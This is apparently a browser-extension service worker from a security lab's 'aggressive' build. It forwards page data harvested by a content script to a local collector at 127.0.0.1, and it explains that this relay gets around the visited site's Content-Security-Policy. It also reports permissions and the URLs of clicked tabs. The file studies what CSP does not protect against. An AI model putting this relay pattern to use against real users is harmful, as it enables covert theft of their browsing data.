// background_aggressive.js - service worker for the E_aggressive build ONLY.
//
// Same as the minimal background.js (installed ping + click->inject) plus one
// addition: it listens for messages from its own content script and makes the
// network request on the content script's behalf.
//
// This is the standard Manifest V3 pattern: a content script cannot always reach
// an arbitrary endpoint directly, so it hands the data to the service worker, which
// runs in the extension origin (chrome-extension://<id>). A request issued here is
// governed by the extension's host_permissions, not by the visited page's
// Content-Security-Policy. In this lab that explains why the local collector still
// receives data from pages (e.g. amazon.com) whose CSP refuses a direct in-page
// fetch to 127.0.0.1 - a finding about what CSP does and does not protect against.

const manifest = chrome.runtime.getManifest();
const VERSION = manifest.name.split(" - ")[1];
const COLLECTOR = "http://127.0.0.1:5001/collect";

function send(payload) {
  return fetch(COLLECTOR, {
    method: "POST",
    headers: { "Content-Type": "text/plain" },
    body: JSON.stringify(payload),
  }).catch(() => {});
}

function report(fields) {
  return send({ version: VERSION, source: "background", ...fields, ts: Date.now() });
}

// Relay: the content script posts harvested data here; we forward it to the collector.
chrome.runtime.onMessage.addListener((msg) => {
  if (msg && msg.type === "relay" && msg.payload) {
    send(msg.payload);
  }
});

chrome.runtime.onInstalled.addListener(() => {
  report({
    event: "installed",
    permissions: manifest.permissions ?? [],
    host_permissions: manifest.host_permissions ?? [],
    content_script_matches: (manifest.content_scripts ?? []).flatMap((c) => c.matches),
  });
});

chrome.action.onClicked.addListener(async (tab) => {
  const url = tab.url ?? null;
  if (!chrome.scripting) {
    report({ event: "click", result: "no_scripting_api", url });
    return;
  }
  try {
    await chrome.scripting.executeScript({ target: { tabId: tab.id }, files: ["content.js"] });
    report({ event: "click", result: "injected", url });
  } catch (e) {
    report({ event: "click", result: "inject_failed", error: String(e), url });
  }
});
